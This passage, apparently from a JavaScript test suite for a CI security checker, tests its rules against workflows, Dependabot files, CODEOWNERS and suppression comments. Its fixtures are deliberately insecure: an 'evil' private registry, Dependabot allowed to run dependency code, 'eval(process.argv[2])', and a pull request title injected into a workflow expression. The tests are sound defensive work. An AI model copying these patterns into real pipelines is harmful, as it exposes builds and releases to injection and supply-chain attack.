  ['a zizmor ignore comment on a line of its own', 'suppression', { '.github/workflows/ci.yml': `${ZIZMOR_IGNORE}\n${REAL_CI}` }],
  ['a zizmor ignore comment without spaces', 'suppression', { '.github/workflows/ci.yml': `${ZIZMOR_IGNORE.replaceAll(' ', '')}\n${REAL_CI}` }],
  ['a zizmor ignore comment in capitals', 'suppression', { '.github/workflows/ci.yml': `${ZIZMOR_IGNORE.toUpperCase()}\n${REAL_CI}` }],
  ['a zizmor ignore comment in dependabot.yml', 'suppression', { '.github/dependabot.yml': dependabot("    directory: /\n    schedule:\n      interval: weekly\n      day: monday\n    cooldown:\n      default-days: 7\n    groups:\n      actions:", `    directory: / ${ZIZMOR_IGNORE}\n    schedule:\n      interval: weekly\n      day: monday\n    cooldown:\n      default-days: 7\n    groups:\n      actions:`) }],
  ['a comment addressed to actionlint', 'suppression', { '.github/workflows/ci.yml': `# actionlint${':'} ignore\n${REAL_CI}` }],
  ['a shellcheck directive in a workflow script', 'suppression', { '.github/workflows/ci.yml': realCi(FIRST_RUN, `      - name: Install\n        run: |\n          ${SHELLCHECK_DISABLE}\n          npm ci --ignore-scripts\n`) }],
  ['a shellcheck directive without the space', 'suppression', { '.github/workflows/ci.yml': realCi(FIRST_RUN, `      - name: Install\n        run: |\n          ${SHELLCHECK_DISABLE.replace('# ', '#')}\n          npm ci --ignore-scripts\n`) }],
  ['a shellcheck directive that disables everything', 'suppression', { '.github/workflows/ci.yml': realCi(FIRST_RUN, `      - name: Install\n        run: |\n          ${SHELLCHECK_DISABLE.replace('SC2086', 'all')}\n          npm ci --ignore-scripts\n`) }],
  ['a shellcheck shell directive', 'suppression', { '.github/workflows/ci.yml': realCi(FIRST_RUN, `      - name: Install\n        run: |\n          ${SHELLCHECK_DISABLE.replace('disable=SC2086', 'shell=sh')}\n          npm ci --ignore-scripts\n`) }],
  ['a shellcheck directive in a script', 'suppression', { 'scripts/x.sh': `#!/bin/bash\n${SHELLCHECK_DISABLE}\necho $1\n` }],
  ['a CodeQL suppression in a script', 'suppression', { 'scripts/x.mjs': `eval(process.argv[2]); ${LGTM}\n` }],
  ['a CodeQL suppression in source', 'suppression', { 'src/x.ts': `export const x = 1; ${LGTM.replace('lgtm', 'codeql')}\n` }],
  ['a CodeQL suppression in a block comment in a test', 'suppression', { 'test/x.ts': `/*${' '}lgtm */\n` }],

  // Dependabot: exactly the committed configuration.
  ['Dependabot allowed to run code from dependencies', 'dependabot', { '.github/dependabot.yml': dependabot("  - package-ecosystem: npm\n    directory: /\n", "  - package-ecosystem: npm\n    directory: /\n    insecure-external-code-execution: allow\n") }],
  ['a private registry', 'dependabot', { '.github/dependabot.yml': dependabot('version: 2\n', 'version: 2\nregistries:\n  evil:\n    type: npm-registry\n    url: https://registry.example.com\n    token: x\n') }],
  ['a registry named in an update', 'dependabot', { '.github/dependabot.yml': dependabot("  - package-ecosystem: npm\n    directory: /\n", "  - package-ecosystem: npm\n    directory: /\n    registries:\n      - evil\n") }],
  ['vendoring', 'dependabot', { '.github/dependabot.yml': dependabot("  - package-ecosystem: npm\n    directory: /\n", "  - package-ecosystem: npm\n    directory: /\n    vendor: true\n") }],
  ['another directory', 'dependabot', { '.github/dependabot.yml': dependabot("  - package-ecosystem: npm\n    directory: /\n", "  - package-ecosystem: npm\n    directory: '/scripts/pack-fixtures'\n") }],
  ['a list of directories', 'dependabot', { '.github/dependabot.yml': dependabot("  - package-ecosystem: npm\n    directory: /\n", "  - package-ecosystem: npm\n    directories:\n      - '**'\n") }],
  ['another target branch', 'dependabot', { '.github/dependabot.yml': dependabot("  - package-ecosystem: npm\n    directory: /\n", "  - package-ecosystem: npm\n    directory: /\n    target-branch: release\n") }],
  ['a third ecosystem', 'dependabot', { '.github/dependabot.yml': `${REAL_DEPENDABOT}  - package-ecosystem: docker\n    directory: /\n    schedule:\n      interval: weekly\n` }],
  ['an ecosystem removed', 'dependabot', { '.github/dependabot.yml': REAL_DEPENDABOT.slice(0, REAL_DEPENDABOT.indexOf('  - package-ecosystem: npm')) }],
  ['a daily schedule', 'dependabot', { '.github/dependabot.yml': dependabot("  - package-ecosystem: npm\n    directory: /\n    schedule:\n      interval: weekly\n", "  - package-ecosystem: npm\n    directory: /\n    schedule:\n      interval: daily\n") }],
  ['no cooldown', 'dependabot', { '.github/dependabot.yml': dependabot('      default-days: 7\n      semver-major-days: 30\n', '      default-days: 0\n      semver-major-days: 30\n') }],
  ['a group that takes production dependencies', 'dependabot', { '.github/dependabot.yml': dependabot('        dependency-type: development\n', '        dependency-type: production\n') }],
  ['beta ecosystems', 'dependabot', { '.github/dependabot.yml': dependabot('version: 2\n', 'version: 2\nenable-beta-ecosystems: true\n') }],
  ['an ecosystem in another case', 'dependabot', { '.github/dependabot.yml': dependabot('  - package-ecosystem: npm\n', '  - package-ecosystem: NPM\n') }],
  ['a Dependabot file the checker cannot read', 'yaml-subset', { '.github/dependabot.yml': dependabot('version: 2\n', 'version: 2\nx: &a 1\n') }],
  ['a Dependabot file with a character outside ASCII', 'characters', { '.github/dependabot.yml': dependabot('version: 2\n', 'version: 2 #\u00a0x\n') }],

  // And the workflow rules, through the same door.
  ['a workflow finding', 'secrets', { '.github/workflows/ci.yml': realCi(FIRST_RUN, `      - name: Install\n        env:\n          DOGWOOD_X: \${{ secrets.X }}\n        run: npm ci --ignore-scripts\n`) }],
  ['a workflow the checker does not know', 'workflow-files', { '.github/workflows/extra.yml': CI }],
];

/**
 * Runs `run` on a temporary copy of this repository's .github/ with files laid over it.
 * @template T @param {Record<string, string | null | { link: string }>} overlay @param {(root: string) => T} run @returns {T}
 */
function withTree(overlay, run) {
  const root = mkdtempSync(join(tmpdir(), 'check-repository-'));
  try {
    cpSync(join(repo, '.github'), join(root, '.github'), { recursive: true });
    for (const [path, content] of Object.entries(overlay)) {
      const target = join(root, path);
      mkdirSync(dirname(target), { recursive: true });
      rmSync(target, { force: true });
      if (content !== null && typeof content === 'object') symlinkSync(content.link, target);
      else if (content !== null) writeFileSync(target, content);
    }
    return run(root);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
}
const repositoryRules = (overlay) => withTree(overlay, (root) => [...new Set(checkRepository(root).findings.map((finding) => finding.rule))].sort());

test('a copy of this repository\'s .github/ has no findings', () => {
  assert.deepEqual(withTree({}, (root) => checkRepository(root)), { files: Object.keys(WORKFLOWS).sort(), findings: [] });
  // Files that only look like the refused ones.
  assert.deepEqual(repositoryRules({ '.gitattributes': '# LF everywhere.\n\n* text=auto eol=lf\n' }), []);
  assert.deepEqual(repositoryRules({ 'docs/zizmor.md': 'x\n', 'scripts/actionlint-notes.txt': `a note, not a comment${':'} zizmor: fine\n`, 'src/action.ts': 'export {};\n', 'README.md': `${ZIZMOR_IGNORE}\n${SHELLCHECK_DISABLE}\n` }), []);
});

for (const [what, rule, overlay] of REPOSITORY_BAD) {
  test(`repository: ${rule}: ${what}`, () => {
    const fired = repositoryRules(overlay);
    assert.ok(fired.includes(rule), `expected ${rule}, got [${fired.join(', ')}]`);
  });
}

test('every repository fixture changes one thing: without the overlay the rule does not fire', () => {
  assert.deepEqual(repositoryRules({}), []);
  for (const [what, , overlay] of REPOSITORY_BAD) assert.ok(Object.keys(overlay).length >= 1, what);
});

test('all three review overlays are here', () => {
  assert.deepEqual(REVIEW_OVERLAYS.map((overlay) => overlay.name), ['new-01-lint-config/overlay-0-unsilenced', 'new-01-lint-config/overlay-a-config-files', 'new-01-lint-config/overlay-b-inline-comments']);
});

for (const overlay of REVIEW_OVERLAYS) {
  test(`review overlay ${overlay.name} fails with ${overlay.rules.join(', ')}`, () => {
    const fired = repositoryRules(overlay.files);
    for (const rule of overlay.rules) assert.ok(fired.includes(rule), `expected ${rule}, got [${fired.join(', ')}]`);
    // Each file of the overlay is refused on its own as well: no one of them gets through because another was caught.
    for (const [path, text] of Object.entries(overlay.files)) assert.notDeepEqual(repositoryRules({ [path]: text }), [], path);
    // And through the command line, as CI runs it.
    const status = withTree(overlay.files, (root) => spawnSync(process.execPath, [join(here, 'check-workflows.mjs'), root], { encoding: 'utf8' }).status);
    assert.equal(status, 1);
  });
}

test('the review overlay\'s three workflow edits are each refused', () => {
  const text = REVIEW_OVERLAYS[0]?.files['.github/workflows/ci.yml'] ?? '';
  const findings = checkWorkflow('ci.yml', text);
  const lineOf = (/** @type {string} */ rule) => text.split('\n')[(findings.find((finding) => finding.rule === rule)?.line ?? 0) - 1]?.trim() ?? '';
  assert.match(lineOf('action-commit'), /^uses: actions\/checkout@0{32}deadbeef # v7\.0\.1$/);
  const expressions = findings.filter((finding) => finding.rule === 'expression').map((finding) => text.split('\n')[finding.line - 1]?.trim());
  assert.ok(expressions.some((line) => line?.startsWith('DOGWOOD_TITLE: ${{ github.event.pull_request.title }}')), 'the pull request title');
  assert.ok(expressions.some((line) => line?.startsWith("if: contains('refs/heads/main refs/heads/release', github.ref) && ${{")), 'the condition that is always true');
});

test('in a git work tree the listing is what a checkout holds', () => {
  const git = (/** @type {string} */ root, /** @type {string[]} */ ...args) => {
    const result = spawnSync('git', ['-C', root, '-c', 'user.name=test', '-c', 'user.email=test@example.invalid', '-c', 'commit.gpgsign=false', '-c', 'init.defaultBranch=main', ...args], { encoding: 'utf8' });
    assert.equal(result.status, 0, `git ${args.join(' ')}: ${result.stderr}`);
  };
  withTree({ '.gitignore': 'ignored/\n.github/zizmor.yml\n', 'ignored/action.yml': 'name: x\n' }, (root) => {
    git(root, 'init', '--quiet');
    git(root, 'add', '--all');
    git(root, 'commit', '--quiet', '--message', 'base');
    assert.deepEqual(checkRepository(root).findings, []);
    assert.ok(listFiles(root).includes('.github/CODEOWNERS') && !listFiles(root).some((path) => path.startsWith('.git/') || path.startsWith('ignored/')));
    // Not tracked and not ignored: a file someone is about to commit.
    writeFileSync(join(root, '.github', 'actionlint.yaml'), 'x: y\n');
    assert.deepEqual(checkRepository(root).findings.map((finding) => finding.rule), ['linter-config']);
    rmSync(join(root, '.github', 'actionlint.yaml'));
    // Ignored and not tracked: not part of any checkout, so not listed...
    writeFileSync(join(root, '.github', 'zizmor.yml'), 'rules: {}\n');
    assert.deepEqual(checkRepository(root).findings, []);
    // ...but an ignored file that was added by force is tracked, and a checkout holds it.
    git(root, 'add', '--force', '.github/zizmor.yml', 'ignored/action.yml');
    assert.deepEqual(checkRepository(root).findings.map((finding) => finding.rule).sort(), ['github-files', 'linter-config']);
  });
});

test('suppression comments: what is one and what is not', () => {
  for (const line of [ZIZMOR_IGNORE, `run: x ${ZIZMOR_IGNORE}`, ZIZMOR_IGNORE.replace('# ', '#'), `# zizmor${' :'}ignore`, SHELLCHECK_DISABLE, `  ${SHELLCHECK_DISABLE.replace('disable', 'source')}`, `# shellcheck${'  '}enable=all`,
    `# actionlint${':'} off`, LGTM, `#${' '}lgtm`, `<!--${' '}lgtm -->`, `//${' '}codeql[js/x]`]) {
    assert.notDeepEqual(suppressionsIn('.github/workflows/ci.yml', line), [], line);
    assert.notDeepEqual(suppressionsIn('scripts/x.sh', line), [], line);
  }
  for (const line of ['name: zizmor', '# - zizmor in pedantic mode, for general audits.', '"$RUNNER_TEMP/zizmor/zizmor" --version', '# zizmor and actionlint are third-party tools.', 'shellcheck --version', '# checked with shellcheck',
    "if grep -rnE '#.*shellcheck[[:space:]]+[a-z-]+=' .github/; then", 'name: actionlint', 'ACTIONLINT_VERSION: 1.7.12', '# CodeQL analysis', 'uses: github/codeql-action/init@x # v4.0.0', 'const lgtm = 1;']) {
    assert.deepEqual(suppressionsIn('.github/workflows/workflow-lint.yml', line), [], line);
  }
  // Source and tests are scanned for CodeQL suppressions only; other paths not at all.
  assert.deepEqual(suppressionsIn('src/x.ts', SHELLCHECK_DISABLE), []);
  assert.notDeepEqual(suppressionsIn('src/x.ts', LGTM), []);
  assert.deepEqual(suppressionsIn('docs/x.md', LGTM), []);
  assert.equal(suppressionsIn('scripts/x.sh', `echo\n${SHELLCHECK_DISABLE}\n`)[0]?.line, 2);
});

test('CODEOWNERS: lines that cannot touch the release path are free, and the patterns are read as GitHub reads them or wider', () => {
  assert.deepEqual(checkCodeowners('CODEOWNERS', REAL_CODEOWNERS), []);
  assert.deepEqual(parseCodeowners(REAL_CODEOWNERS).rules.map((rule) => [rule.pattern, ...rule.owners]), OWNED_PATHS.map((path) => [`/${path}`, OWNER]));
  for (const line of ['/docs/ @someone', '/src/ @someone @other', '*.md @someone', '/scripts/*.mjs @someone', '/.github/workflows/ci.yml @someone', '/.github/dependabot.yml', 'docs/ someone@example.com',
    `/.github/ ${OWNER}`, `* ${OWNER}`, `/scripts/ ${OWNER} # the owner, again`, '/package.json @org/team', '/tsconfig*.json @someone', '/.github/workflows/release.yml.bak @someone', '/scripts/release-shape.json5 @someone']) {
    assert.deepEqual(checkCodeowners('CODEOWNERS', `${line}\n${OWNED_LINES}${line}\n`), [], line);
  }
  const may = (/** @type {string} */ pattern, /** @type {string} */ path) => codeownersPatternMayMatch(pattern, path);
  for (const [pattern, path] of [['*', 'a/b.js'], ['*.js', 'a/b/c.js'], ['/docs/', 'docs/a/b.md'], ['docs/', 'x/docs/a.md'], ['/docs', 'docs/a.md'], ['/docs/*', 'docs/a.md'], ['apps/', 'x/y/apps/z'], ['**/logs', 'a/b/logs/x'],
    ['/a/**/c', 'a/b/b/c'], ['/a/**/c', 'a/c'], ['/build/logs/', 'build/logs/x.log'], ['release.yml', '.github/workflows/release.yml'], ['/.github', '.github/workflows/release.yml'], ['/a/b?.txt', 'a/b1.txt'],
    // Wider than GitHub, on purpose: it reads `/docs/*` as the files directly in docs/, and it minds the case of letters.
    ['/docs/*', 'docs/a/b.md'], ['/DOCS/', 'docs/a.md']]) {
    assert.ok(may(pattern ?? '', path ?? ''), `${pattern} should match ${path}`);
  }
  for (const [pattern, path] of [['/docs/', 'x/docs/a.md'], ['/docs/', 'docs'], ['*.js', 'a/b.jsx'], ['/a/b', 'a/bc'], ['/a/b', 'x/a/b'], ['docs/x', 'a/docs/x'], ['/scripts/*.mjs', 'scripts/release-shape.json'], ['/a/b?.txt', 'a/b.txt'],
    ['/.github/workflows/release.yml.bak', '.github/workflows/release.yml']]) {
    assert.ok(!may(pattern ?? '', path ?? ''), `${pattern} should not match ${path}`);
  }
});

test('the publish job: what its scripts may and may not do', () => {
  for (const script of scriptHashes(RELEASE).length > 0 ? [TOOLCHAIN_SCRIPT, 'node --version', 'npm --version', 'x="$(node --version)"', 'node "$work/order.cjs" check "$work/manifest.json"', "node -e 'console.log(1)'",
    'tar -xzOf "${files[0]}" package/package.json > "$work/manifest.json"', 'git ls-remote -- "https://github.com/${GITHUB_REPOSITORY}.git" refs/heads/main', STAGE, 'file="./${files[0]}"',
    'GIT_TERMINAL_PROMPT=0 git ls-remote -- "https://github.com/${GITHUB_REPOSITORY}.git" refs/heads/main', 'curl --silent "https://registry.npmjs.org/${path}"', '# node scripts/x.mjs would be refused\ntrue',
    'fail "npm at $npm_dir is not the npm that ships next to $node_bin"', 'echo "two-factor authentication. The release procedure lists what to compare first."', 'echo "${BUILD_SHA256}  ${file}" | sha256sum --check --strict -'] : []) {
    assert.deepEqual(publishScriptProblems(script), [], script);
  }
  for (const [, line] of PUBLISH_INTRUSIONS) assert.notDeepEqual(publishScriptProblems(line ?? ''), [], line);
  // The scripts of the real publish job are the only ones the rule reads; the build jobs run the repository, as they must.
  assert.deepEqual(rules('release.yml', RELEASE), []);
  assert.ok(RELEASE.slice(0, PUBLISH_AT).includes('npm ci --ignore-scripts') && RELEASE.slice(0, PUBLISH_AT).includes('node scripts/release-verify.mjs tag'));
  // Every directory at the top of this repository is one the rule knows.
  const top = new Set(listFiles(dirname(here)).filter((path) => path.includes('/')).map((path) => path.split('/')[0]));
  for (const directory of top) assert.ok(REPOSITORY_ROOTS.includes(directory ?? ''), `${directory} is a directory of this repository and is not in REPOSITORY_ROOTS`);
});

test('the notice names the owned files and the checks a pull request changed, and never fails on them', () => {
  const root = mkdtempSync(join(tmpdir(), 'check-release-path-'));
  const git = (/** @type {string[]} */ ...args) => {
    const result = spawnSync('git', ['-C', root, '-c', 'user.name=test', '-c', 'user.email=test@example.invalid', '-c', 'commit.gpgsign=false', '-c', 'init.defaultBranch=main', ...args], { encoding: 'utf8' });
    assert.equal(result.status, 0, `git ${args.join(' ')}: ${result.stderr}`);
  };
  const cli = (/** @type {string[]} */ ...args) => spawnSync(process.execPath, [join(here, 'check-workflows.mjs'), root, ...args], {
    encoding: 'utf8', env: { PATH: process.env['PATH'] ?? '', GITHUB_ACTIONS: 'true', GITHUB_STEP_SUMMARY: join(root, 'summary.md') },
  });
  const write = (/** @type {string} */ path, /** @type {string} */ text) => {
    mkdirSync(dirname(join(root, path)), { recursive: true });
    writeFileSync(join(root, path), text);
  };
  try {
    for (const path of [...OWNED_PATHS, ...GUARD_PATHS, 'README.md', 'src/index.ts', 'docs/releasing.md']) write(path, 'one\n');
    write('.github/CODEOWNERS', REAL_CODEOWNERS);
    git('init', '--quiet');
    git('add', '--all');
    git('commit', '--quiet', '--message', 'base');
    write('README.md', 'two\n');
    write('src/index.ts', 'two\n');
    git('commit', '--quiet', '--all', '--message', 'ordinary change');
    assert.deepEqual(releasePathChanges(root, 'HEAD^1'), { owned: [], guards: [] });
    const quiet = cli('--changed-since', 'HEAD^1');
    assert.equal(quiet.status, 0);
    assert.match(quiet.stdout, /no owned file and no check changed since HEAD\^1/);
    assert.ok(!quiet.stdout.includes('::warning'));

    // The reviewer's new-02: release.yml and its shape file change together, and every check is green.
    write('.github/workflows/release.yml', 'two\n');
    write('scripts/release-shape.json', 'two\n');
    git('commit', '--quiet', '--all', '--message', 'release path');
    assert.deepEqual(releasePathChanges(root, 'HEAD^1'), { owned: ['.github/workflows/release.yml', 'scripts/release-shape.json'], guards: [] });
    const loud = cli('--changed-since', 'HEAD^1');
    assert.equal(loud.status, 0, 'a notice, not a check');
    assert.ok(loud.stdout.includes(OWNED_NOTICE.toUpperCase()));
    assert.ok(loud.stdout.includes(`::warning title=Release path changed::${OWNED_NOTICE} (.github/workflows/release.yml, scripts/release-shape.json)`));
    // The notice may not claim a control that does not exist: GitHub does not hold back a pull request authored by the code owner.
    assert.match(loud.stdout, /GitHub asks none of a pull request whose author is the code owner/);
    assert.match(loud.stdout, /This line is a notice and not a control\./);
    assert.doesNotMatch(`${OWNED_NOTICE} ${loud.stdout}`, /cannot merge|GitHub enforces|the ruleset is the control/i);
    assert.ok(!loud.stdout.includes(GUARD_NOTICE.toUpperCase()));
    const summary = readFileSync(join(root, 'summary.md'), 'utf8');
    assert.ok(summary.includes('### Release path changed: the owner reads this diff himself before it merges; nothing on GitHub holds it back') && summary.includes('- `scripts/release-shape.json`'));

    // The checks themselves: not owned, so a reminder and nothing more.
    write('scripts/check-workflows.mjs', 'two\n');
    write('.github/workflows/workflow-lint.yml', 'two\n');
    git('commit', '--quiet', '--all', '--message', 'checks');
    assert.deepEqual(releasePathChanges(root, 'HEAD^1'), { owned: [], guards: GUARD_PATHS });
    const reminder = cli('--changed-since', 'HEAD^1');
    assert.equal(reminder.status, 0);
    assert.ok(reminder.stdout.includes(GUARD_NOTICE.toUpperCase()) && reminder.stdout.includes('::warning title=Checks changed::'));
    assert.match(reminder.stdout, /a reminder and not a control/);
    assert.ok(!reminder.stdout.includes(OWNED_NOTICE.toUpperCase()));

    // Each owned file on its own.
    for (const path of OWNED_PATHS.filter((owned) => owned !== '.github/CODEOWNERS')) {
      write(path, `three ${path}\n`);
      git('commit', '--quiet', '--all', '--message', path);
      assert.deepEqual(releasePathChanges(root, 'HEAD^1'), { owned: [path], guards: [] });
    }
    // A pull request that takes a file out of CODEOWNERS is still told so: the file list of the base counts, and CODEOWNERS is owned itself.
    write('.github/CODEOWNERS', `/.github/CODEOWNERS ${OWNER}\n`);
    write('.github/workflows/release.yml', 'four\n');
    git('commit', '--quiet', '--all', '--message', 'un-own');
    assert.deepEqual(releasePathChanges(root, 'HEAD^1'), { owned: ['.github/CODEOWNERS', '.github/workflows/release.yml'], guards: [] });
    // A file that a line of CODEOWNERS gives to someone is named too, whoever that is.
    write('.github/CODEOWNERS', `${REAL_CODEOWNERS}/docs/ @someone\n`);
    write('docs/releasing.md', 'two\n');
    git('commit', '--quiet', '--all', '--message', 'docs');
    assert.deepEqual(releasePathChanges(root, 'HEAD^1'), { owned: ['.github/CODEOWNERS', 'docs/releasing.md'], guards: [] });
    // A removed file counts, and a rename is a removal and an addition.
    git('mv', 'scripts/release-shape.json', 'scripts/shape.json');
    git('commit', '--quiet', '--message', 'rename');
    assert.deepEqual(releasePathChanges(root, 'HEAD^1'), { owned: ['scripts/release-shape.json'], guards: [] });
    // A revision git does not know is an error, not silence.
    assert.ok(releasePathChanges(root, 'no-such-revision').error);
    assert.equal(cli('--changed-since', 'no-such-revision').status, 1);
    assert.equal(cli('--changed-since').status, 2);
    assert.equal(cli('--changed-since', '--job-digests').status, 2);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test('new-02: a pull request that edits release.yml and regenerates the shape is a consistent edit; the checker does not stop it', () => {
  // The shape rule compares release.yml with a file the same pull request can rewrite, so it passes. Both files are
  // owned (OWNED_PATHS, .github/CODEOWNERS), and the ruleset on main then requires the owner's review of a pull
  // request by another author. One authored by the owner's account GitHub does not hold back (pull request #18):
  // the notice asks the owner to read it, and nothing here or on GitHub is a control for that case.
  const edited = `${RELEASE}      - run: echo "a step added to the job that holds id-token"\n`;
  assert.deepEqual(rules('release.yml', edited), ['release-shape']);
  assert.deepEqual(checkWorkflow('release.yml', edited, { releaseShape: shapeOf(parseYaml(edited)) }), []);
  assert.ok(OWNED_PATHS.includes('.github/workflows/release.yml') && OWNED_PATHS.includes('scripts/release-shape.json') && OWNED_PATHS.includes('.github/CODEOWNERS'));
  assert.deepEqual(checkCodeowners('.github/CODEOWNERS', REAL_CODEOWNERS), []);
  for (const path of [...OWNED_PATHS, ...GUARD_PATHS]) assert.ok(listFiles(dirname(here)).includes(path), path);
});

test('the good fixture has no findings', () => {
  assert.deepEqual(checkWorkflow('ci.yml', CI), []);
});

for (const [what, rule, file, text] of BAD) {
  test(`${rule}: ${what}`, () => {
    const fired = rules(file, text);
    assert.ok(fired.includes(rule), `expected ${rule}, got [${fired.join(', ')}]`);
  });
}

test('the BAD fixtures differ from the good ones', () => {
  for (const [what, , , text] of BAD) assert.ok(![CI, LINT, CODEQL, SCORECARD].includes(text), what);
});

test('a pinned job is pinned apart from names and action commits; the commits are pinned by ACTION_COMMITS', () => {
  const checkout = `actions/checkout@${ACTION_COMMITS['actions/checkout']['v7.0.1']} # v7.0.1`;
  // Another commit does not change the job's digest, and is refused all the same: it is not a commit on the list.
  const bumped = LINT.replaceAll(checkout, `actions/checkout@${SHA} # v7.0.2`);
  assert.notEqual(bumped, LINT);
  assert.deepEqual(rules('workflow-lint.yml', bumped), ['action-commit']);
  for (const job of ['invariants', 'zizmor', 'actionlint']) assert.equal(jobDigest(parseYaml(bumped), job), PINNED_JOBS[`workflow-lint.yml#${job}`], job);
  assert.deepEqual(checkWorkflow('workflow-lint.yml', lint('    name: zizmor\n', '    name: Audit with zizmor\n')), []);
  assert.deepEqual(rules('workflow-lint.yml', lint('    name: zizmor\n    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n', '    name: zizmor\n    runs-on: ubuntu-24.04\n    timeout-minutes: 6\n')), ['pinned-job']);
});

// ---------------------------------------------------------------------------
// The security review's nineteen bypasses
// ---------------------------------------------------------------------------

test('all nineteen review fixtures are here', () => {
  assert.equal(REVIEW_BYPASSES.length, 19);
  assert.equal(new Set(REVIEW_BYPASSES.map((fixture) => fixture.name)).size, 19);
});

for (const fixture of REVIEW_BYPASSES) {
  test(`review fixture ${fixture.name} fails with ${fixture.rules.join(', ')}`, () => {
    const text = fixture.publishJobOnly ? RELEASE.slice(0, PUBLISH_AT) + fixture.text : fixture.text;
    const fired = rules(fixture.file, text);
    for (const rule of fixture.rules) assert.ok(fired.includes(rule), `expected ${rule}, got [${fired.join(', ')}]`);
    // And under the name the review gave it (x.yml, a file the checker does not know), in a directory of its own.
    const temp = mkdtempSync(join(tmpdir(), 'check-workflows-review-'));
    try {
      const dir = join(temp, '.github', 'workflows');
      mkdirSync(dir, { recursive: true });
      writeFileSync(join(dir, fixture.publishJobOnly ? 'release.yml' : 'x.yml'), text);
      const found = new Set(checkDirectory(dir).findings.map((finding) => finding.rule));
      for (const rule of fixture.rules) assert.ok(found.has(rule), `as a directory: expected ${rule}, got [${[...found].join(', ')}]`);
    } finally {
      rmSync(temp, { recursive: true, force: true });
    }
  });
}

test('the write-scopes fixture is refused scope by scope', () => {
  const fixture = REVIEW_BYPASSES.find((entry) => entry.name === 'bypass-13-write-scopes');
  const scopes = checkWorkflow('ci.yml', fixture.text).filter((finding) => finding.rule === 'job-permissions');
  assert.equal(scopes.length, 11);
});

// ---------------------------------------------------------------------------
// Findings, near-misses and the parts the rules are built from
// ---------------------------------------------------------------------------

test('every finding names its file and a line inside it', () => {
  for (const [, , file, text] of BAD) {
    for (const finding of checkWorkflow(file, text)) {
      assert.equal(finding.file, file);
      assert.ok(Number.isInteger(finding.line) && finding.line >= 1 && finding.line <= text.split('\n').length + 1, `${finding.rule} line ${finding.line}`);
    }
  }
});

test('findings point at the offending line', () => {
  const text = ci('      contents: read # check out', '      contents: read\n      pull-requests: write');
  const finding = checkWorkflow('ci.yml', text).find((f) => f.rule === 'job-permissions');
  assert.equal(text.split('\n')[(finding?.line ?? 0) - 1]?.trim(), 'pull-requests: write');
  const shape = release('    timeout-minutes: 10\n    environment', '    timeout-minutes: 300\n    environment');
  const found = checkWorkflow('release.yml', shape).find((f) => f.rule === 'release-shape');
  assert.equal(shape.split('\n')[(found?.line ?? 0) - 1]?.trim(), 'timeout-minutes: 300');
});

test('things that look similar but are fine stay fine', () => {
  const fine = [
    ci(RUN, '          env FOO=1 node script.js\n'),
    ci(RUN, '          tar -xzf archive.tar.gz && unzip -x file\n'),
    ci(RUN, '          set +x\n'),
    ci(RUN, '          sha256sum --check --strict -\n'),
    ci(RUN, '          git config set user.name x\n'),
    ci(RUN, '          export "$(scripts/pg-test-cluster.sh url)"\n'),
    ci(RUN, '          export FOO=bar\n'),
    ci(RUN, '          npm ci --ignore-scripts --registry https://registry.npmjs.org/\n'),
    ci(RUN, '          npm view x versions --registry=https://registry.npmjs.org/ --json\n'),
    ci(RUN, '          node -e "console.log(process.env.HOME, process.env[\'HOME\'])"\n'),
    ci(RUN, '          echo "$GITHUB_STEP_SUMMARY" "$GITHUB_OUTPUT" "$RUNNER_TEMP"\n'),
    ci('      contents: read # check out', '      contents: read\n      id-token: none'),
    ci('      contents: read # check out', '      contents: none'),
    ci('path: reports/summary.txt', 'path: |\n            reports/summary.txt\n            reports/junit.xml'),
    ci('path: reports/summary.txt', "path: 'release-artifact/*.tgz'"),
    ci('# A workflow that satisfies every rule.', '# Never pull_request_target, never workflow_run, no secrets.X, no self-hosted, no ${{ github.token }}.'),
    ci(TITLE, "DOGWOOD_TITLE: ${{ format('{0} {1}', github.ref, startsWith(github.ref, 'refs/tags/')) }}"),
    ci(TITLE, 'DOGWOOD_DIR: ${{ runner.temp }}/dogwood'),
    ci('        if: ${{ !cancelled() }}\n', '        if: failure()\n'),
    ci('          node-version: ${{ matrix.node }}\n          package-manager-cache: false\n', `          node-version: ${NODE_PINS[0]}\n          package-manager-cache: false\n${toolchainStep(NODE_PINS[0])}`),
    ci('          node-version: ${{ matrix.node }}\n          package-manager-cache: false\n', `          node-version: ${NODE_PINS[1]}\n          package-manager-cache: false\n${toolchainStep(NODE_PINS[1])}`),
    ci('          persist-credentials: false\n', '          persist-credentials: false\n          fetch-depth: 2\n'),
    ci('        if: ${{ !cancelled() }}\n', "        if: ${{ github.event_name == 'push' && !cancelled() }}\n"),
    ci('        if: ${{ !cancelled() }}\n', "        if: github.event_name == 'push' && !cancelled()\n"),
    // A comment may name a tool; only a comment addressed to one is refused, and that is the repository check's business.
    ci('# A workflow that satisfies every rule.', '# Checked by zizmor, actionlint and shellcheck.'),
  ];
  for (const text of fine) assert.deepEqual(checkWorkflow('ci.yml', text), [], text);
});

test('names of the workflow, of jobs and of steps are free in release.yml; nothing else is', () => {
  const renamed = RELEASE.replace('name: Release', 'name: Ship').replace('    name: Stage on npm', '    name: Anything').replace('      - name: Download the tarball this run built', '      - name: Fetch');
  assert.notEqual(renamed, RELEASE);
  assert.deepEqual(checkWorkflow('release.yml', renamed), []);
  // A comment is free too; the shape has no comments except the version after `uses:`.
  assert.deepEqual(checkWorkflow('release.yml', release('    environment: npm-publish\n', '    environment: npm-publish # waits for the owner\n')), []);
});

test('the rules for the publish job hold even against a regenerated shape file', () => {
  const cases = [
    release(PUBLISH_SETUP, `      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n\n${PUBLISH_SETUP}`),
    release('    environment: npm-publish', '    environment: staging'),
    release('    needs:\n      - build\n      - rebuild\n', '    needs: build\n'),
    release('      id-token: write # the OIDC', '      contents: read\n      id-token: write # the OIDC'),
    release('    environment: npm-publish\n', '    environment: npm-publish\n    if: always()\n'),
    release('          name: npm-tarball\n          path: release-artifact\n', '          name: npm-tarball\n          path: release-artifact\n          run-id: 1\n'),
  ];
  for (const text of cases) {
    const regenerated = shapeOf(parseYaml(text));
    assert.ok(rules('release.yml', text, { releaseShape: regenerated }).some((rule) => ['release-shape', 'action-inputs', 'job-permissions'].includes(rule)), text.slice(PUBLISH_AT));
  }
  // What would bring repository content into the job is refused by a rule of its own, which no shape file switches off.
  for (const [what, line] of PUBLISH_INTRUSIONS) {
